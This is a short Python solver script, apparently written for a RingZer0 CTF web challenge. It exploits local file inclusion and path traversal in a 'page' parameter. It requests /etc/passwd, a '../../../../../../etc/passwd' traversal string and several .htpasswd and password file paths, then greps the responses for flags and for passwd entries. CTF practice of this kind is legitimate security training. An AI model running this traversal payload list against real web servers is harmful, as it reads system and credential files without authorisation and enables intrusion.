#!/usr/bin/env python3
import html
import re
from urllib.parse import urlencode
from urllib.request import Request, urlopen


BASE = "http://challenges.ringzer0ctf.com:10075/"


def fetch(page: str) -> str:
    url = BASE + "?" + urlencode({"page": page})
    req = Request(url, headers={"User-Agent": "ctf-solve/1.0"})
    with urlopen(req, timeout=8) as r:
        return r.read().decode("utf-8", "replace")


def visible_text(markup: str) -> str:
    text = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", "", markup)
    text = re.sub(r"(?s)<[^>]+>", "\n", text)
    return html.unescape(text)


def main() -> int:
    targets = [
        "/etc/passwd",
        "../../../../../../etc/passwd",
        "/etc/apache2/.htpasswd",
        "/var/www/.htpasswd",
        "/var/www/html/.htpasswd",
        "/var/www/html/password",
        "/var/www/html/password.txt",
        "/var/www/password.txt",
    ]
    for target in targets:
        print(f"=== {target}", flush=True)
        try:
            raw = fetch(target)
        except Exception as exc:
            print(f"ERROR {exc}", flush=True)
            continue
        text = visible_text(raw)
        hits = re.findall(r"FLAG-[A-Za-z0-9][A-Za-z0-9_{}:;.,@#%+=/!$^*()\\[\\]\\-]*", text)
        if hits:
            for hit in hits:
                print(f"FLAG_HIT {hit}", flush=True)
        for line in text.splitlines():
            if "FLAG-" in line or "root:" in line or "www-data" in line:
                print(line.strip(), flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
